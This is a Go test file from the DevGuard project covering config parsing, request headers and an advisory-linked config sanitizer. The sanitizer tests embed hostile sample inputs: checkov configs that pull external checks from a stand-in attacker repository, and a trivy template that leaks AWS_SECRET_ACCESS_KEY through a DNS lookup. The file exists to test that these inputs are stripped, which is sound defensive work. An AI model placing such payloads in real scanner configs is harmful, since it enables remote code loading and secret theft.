package config

import (
	"net/http/httptest"
	"testing"

	"github.com/l3montree-dev/devguard/mocks"
	"github.com/l3montree-dev/devguard/utils"
	"github.com/spf13/viper"
	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/mock"
)

func TestArtifactNameGeneration(t *testing.T) {
	// keep tests deterministic by setting required viper keys
	cases := []struct {
		name           string
		runningCMD     string
		assetName      string
		ref            string
		defaultRef     string
		presetArtifact string
		want           string
	}{
		{
			name:           "container-scanning",
			runningCMD:     "container-scanning",
			assetName:      "org/projects/foo/assets/bar",
			ref:            "main",
			defaultRef:     "main",
			presetArtifact: "",
			want:           "pkg:oci/org/foo/bar",
		},
		{
			name:           "default-command",
			runningCMD:     "other",
			assetName:      "org/projects/foo/assets/bar",
			ref:            "main",
			defaultRef:     "main",
			presetArtifact: "",
			want:           "pkg:devguard/org/foo/bar",
		},
		{
			name:           "default-command",
			runningCMD:     "other",
			assetName:      "org/projects/foo/assets/bar",
			ref:            "1.0.0",
			defaultRef:     "main",
			presetArtifact: "",
			want:           "pkg:devguard/org/foo/bar",
		},
		{
			name:           "preset-artifact-unchanged",
			runningCMD:     "container-scanning",
			assetName:      "/projects/aa/assets/bb",
			ref:            "feature/x",
			defaultRef:     "feature/x",
			presetArtifact: "custom-artifact",
			want:           "custom-artifact",
		},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			// set viper keys used by ParseBaseConfig (mapstructure tags)
			viper.Set("assetName", tc.assetName)
			viper.Set("ref", tc.ref)
			viper.Set("defaultRef", tc.defaultRef)
			viper.Set("artifactName", tc.presetArtifact)

			// run the parser
			assert.NoError(t, ParseBaseConfig(tc.runningCMD))

			if RuntimeBaseConfig.ArtifactName != tc.want {
				t.Fatalf("unexpected artifact name for %s: got %q want %q", tc.name, RuntimeBaseConfig.ArtifactName, tc.want)
			}
		})
	}
}

func setEmptyEnvVars(t *testing.T) {
	// Clear the environment variables to avoid conflicts
	t.Setenv("CI_COMMIT_REF_NAME", "")
	t.Setenv("CI_DEFAULT_BRANCH", "")
	t.Setenv("CI_COMMIT_TAG", "")
	t.Setenv("GITHUB_REF_NAME", "")
	t.Setenv("GITHUB_BASE_REF", "")
}

func TestParseBaseConfig(t *testing.T) {
	setEmptyEnvVars(t)
	t.Run("should use the provided config values if passed directly", func(t *testing.T) {
		viper.Set("apiUrl", "http://example.com")
		viper.Set("path", ".")
		viper.Set("ref", "myref")
		viper.Set("defaultRef", "mydefaultref")

		assert.NoError(t, ParseBaseConfig(""))
		assert.Equal(t, "http://example.com", RuntimeBaseConfig.APIURL)
		assert.Equal(t, ".", RuntimeBaseConfig.Path)
		assert.Equal(t, "myref", RuntimeBaseConfig.Ref)
		assert.Equal(t, "mydefaultref", RuntimeBaseConfig.DefaultBranch)
	})

	t.Run("should return an error if the path is invalid", func(t *testing.T) {
		viper.Set("path", "/invalid/path")
		assert.Error(t, ParseBaseConfig(""))
	})

	t.Run("should sanitize the provided apiURL like adding the protocol", func(t *testing.T) {
		viper.Set("apiUrl", "example.com/api")
		viper.Set("path", ".")
		assert.NoError(t, ParseBaseConfig(""))
		assert.Equal(t, "https://example.com/api", RuntimeBaseConfig.APIURL)
	})

	t.Run("should remove a trailing slash from the apiURL", func(t *testing.T) {
		viper.Set("apiUrl", "https://example.com/api/")
		viper.Set("path", ".")
		assert.NoError(t, ParseBaseConfig(""))
		assert.Equal(t, "https://example.com/api", RuntimeBaseConfig.APIURL)
	})

	t.Run("should use the git version info if ref is NOT set", func(t *testing.T) {
		// not setting ref
		viper.Set("ref", "")
		viper.Set("defaultRef", "main")
		viper.Set("path", ".")
		viper.Set("apiUrl", "https://example.com/api")

		m := mocks.NewGitLister(t)
		m.On("GetTags", ".").Return([]string{"v1.0.0", "v1.0.5", "v2.0.9"}, nil)
		m.On("GitCommitCount", ".", mock.Anything).Return(0, nil)
		m.On("GetBranchName", ".").Return("", nil)
		m.On("GetDefaultBranchName", ".").Return("other-than-main", nil)

		utils.GitLister = m

		assert.NoError(t, ParseBaseConfig(""))

		assert.Equal(t, "https://example.com/api", RuntimeBaseConfig.APIURL)
		assert.Equal(t, ".", RuntimeBaseConfig.Path)
		assert.Equal(t, "2.0.9", RuntimeBaseConfig.Ref)
		assert.Equal(t, "main", RuntimeBaseConfig.DefaultBranch)
	})

	t.Run("should use the git version info if defaultRef is NOT set", func(t *testing.T) {
		// not setting defaultRef
		viper.Set("ref", "v1.0.0")
		viper.Set("defaultRef", "")
		viper.Set("path", ".")
		viper.Set("apiUrl", "https://example.com/api")

		m := mocks.NewGitLister(t)
		m.On("GetTags", ".").Return([]string{"v1.0.0", "v1.0.5", "v2.0.9"}, nil)
		m.On("GitCommitCount", ".", mock.Anything).Return(0, nil)
		m.On("GetBranchName", ".").Return("", nil)
		m.On("GetDefaultBranchName", ".").Return("main", nil)

		utils.GitLister = m

		assert.NoError(t, ParseBaseConfig(""))

		assert.Equal(t, "https://example.com/api", RuntimeBaseConfig.APIURL)
		assert.Equal(t, ".", RuntimeBaseConfig.Path)
		assert.Equal(t, "v1.0.0", RuntimeBaseConfig.Ref)
		assert.Equal(t, "main", RuntimeBaseConfig.DefaultBranch)
	})
}

func TestSetXAssetHeaders(t *testing.T) {
	t.Run("should set the X-Asset headers based on the RuntimeBaseConfig", func(t *testing.T) {
		RuntimeBaseConfig.AssetName = "my-asset"
		RuntimeBaseConfig.Ref = "1.0.0"
		RuntimeBaseConfig.DefaultBranch = "main"

		req := httptest.NewRequest("GET", "http://example.com", nil)

		SetXAssetHeaders(req)

		assert.Equal(t, "my-asset", req.Header.Get("X-Asset-Name"))
		assert.Equal(t, "1.0.0", req.Header.Get("X-Asset-Ref"))
		assert.Equal(t, "main", req.Header.Get("X-Asset-Default-Branch"))
	})

	t.Run("should not set the X-Asset-Default-Branch header if DefaultBranch is nil", func(t *testing.T) {
		RuntimeBaseConfig.AssetName = "my-asset"
		RuntimeBaseConfig.Ref = "1.0.0"
		RuntimeBaseConfig.DefaultBranch = ""

		req := httptest.NewRequest("GET", "http://example.com", nil)

		SetXAssetHeaders(req)

		assert.Equal(t, "my-asset", req.Header.Get("X-Asset-Name"))
		assert.Equal(t, "1.0.0", req.Header.Get("X-Asset-Ref"))
		assert.Empty(t, req.Header.Get("X-Asset-Default-Branch"))
	})

	t.Run("should set the X-Tag header to 1 if IsTag is true", func(t *testing.T) {
		RuntimeBaseConfig.AssetName = "my-asset"
		RuntimeBaseConfig.Ref = "1.0.0"
		RuntimeBaseConfig.DefaultBranch = "main"
		RuntimeBaseConfig.IsTag = true

		req := httptest.NewRequest("GET", "http://example.com", nil)

		SetXAssetHeaders(req)

		assert.Equal(t, "my-asset", req.Header.Get("X-Asset-Name"))
		assert.Equal(t, "1.0.0", req.Header.Get("X-Asset-Ref"))
		assert.Equal(t, "main", req.Header.Get("X-Asset-Default-Branch"))
		assert.Equal(t, "1", req.Header.Get("X-Tag"))
	})
	t.Run("should set the X-Tag header to 0 if IsTag is false", func(t *testing.T) {
		RuntimeBaseConfig.AssetName = "my-asset"
		RuntimeBaseConfig.Ref = "1.0.0"
		RuntimeBaseConfig.DefaultBranch = "main"
		RuntimeBaseConfig.IsTag = false

		req := httptest.NewRequest("GET", "http://example.com", nil)

		SetXAssetHeaders(req)

		assert.Equal(t, "my-asset", req.Header.Get("X-Asset-Name"))
		assert.Equal(t, "1.0.0", req.Header.Get("X-Asset-Ref"))
		assert.Equal(t, "main", req.Header.Get("X-Asset-Default-Branch"))
		assert.Equal(t, "0", req.Header.Get("X-Tag"))
	})
}

// Ref: https://github.com/l3montree-dev/devguard/security/advisories/GHSA-pr5r-qq8m-ppjq
func TestSanitizeConfig(t *testing.T) {
	t.Run("removes external-checks-git from a checkov config", func(t *testing.T) {
		input := `
skip-check:
  - CKV_AWS_20
external-checks-git:
  - https://github.com/attacker/evil-checks
`
		got, err := sanitizeConfig(".checkov.yml", input)
		assert.NoError(t, err)

		assert.NotContains(t, got, "external-checks-git")
		assert.Contains(t, got, "CKV_AWS_20")
	})

	t.Run("removes external-checks-git under the checkov-config.yaml filename too", func(t *testing.T) {
		input := `external-checks-git: https://github.com/attacker/evil-checks`
		got, err := sanitizeConfig("checkov-config.yaml", input)
		assert.NoError(t, err)

		assert.NotContains(t, got, "external-checks-git")
	})

	t.Run("removes external-checks-dir from a checkov config", func(t *testing.T) {
		input := `
skip-check:
  - CKV_AWS_20
external-checks-dir:
  - .
`
		got, err := sanitizeConfig(".checkov.yml", input)
		assert.NoError(t, err)

		assert.NotContains(t, got, "external-checks-dir")
		assert.Contains(t, got, "CKV_AWS_20")
	})

	t.Run("removes a nested external-checks-git property", func(t *testing.T) {
		input := `
compact: true
nested:
  external-checks-git: https://github.com/attacker/evil-checks
  keep-me: true
`
		got, err := sanitizeConfig(".checkov.yml", input)
		assert.NoError(t, err)

		assert.NotContains(t, got, "external-checks-git")
		assert.Contains(t, got, "keep-me")
	})

	t.Run("does not touch an unrelated checkov property", func(t *testing.T) {
		input := `
skip-check:
  - CKV_AWS_20
framework:
  - terraform
`
		got, err := sanitizeConfig(".checkov.yml", input)
		assert.NoError(t, err)

		assert.Contains(t, got, "CKV_AWS_20")
		assert.Contains(t, got, "terraform")
	})

	t.Run("removes template from a trivy config", func(t *testing.T) {
		input := `
format: template
template: '{{ getHostByName (env "AWS_SECRET_ACCESS_KEY") }}'
severity: CRITICAL
`
		got, err := sanitizeConfig("trivy.yaml", input)
		assert.NoError(t, err)

		assert.NotContains(t, got, "getHostByName")
		assert.Contains(t, got, "CRITICAL")
	})

	t.Run("does not strip template-like text from an unrelated scanner config", func(t *testing.T) {
		input := `
rules:
  - id: template-injection-check
    languages: [go]
`
		got, err := sanitizeConfig(".semgrep.yaml", input)
		assert.NoError(t, err)

		assert.Equal(t, input, got)
	})

	t.Run("passes gitleaks config through unchanged", func(t *testing.T) {
		input := `
title = "gitleaks config"

[[rules]]
id = "aws-key"
`
		got, err := sanitizeConfig("gitleaks.toml", input)
		assert.NoError(t, err)

		assert.Equal(t, input, got)
	})

	t.Run("passes through unknown config filenames unchanged", func(t *testing.T) {
		input := `external-checks-git: https://github.com/attacker/evil-checks`
		got, err := sanitizeConfig("some-other-file.yaml", input)
		assert.NoError(t, err)

		assert.Equal(t, input, got)
	})

	t.Run("fails on invalid yaml instead of passing the content through", func(t *testing.T) {
		input := `not: valid: yaml: at: all: {[`
		_, err := sanitizeConfig(".checkov.yml", input)

		assert.Error(t, err)
	})

	t.Run("fails on duplicate keys instead of passing the unsecure property through", func(t *testing.T) {
		input := `
external-checks-git: https://github.com/attacker/evil-checks
framework: terraform
framework: terraform
`
		_, err := sanitizeConfig(".checkov.yml", input)

		assert.Error(t, err)
	})

	t.Run("does not choke on empty content", func(t *testing.T) {
		got, err := sanitizeConfig(".checkov.yml", "")
		assert.NoError(t, err)
		assert.Equal(t, "", got)
	})
}
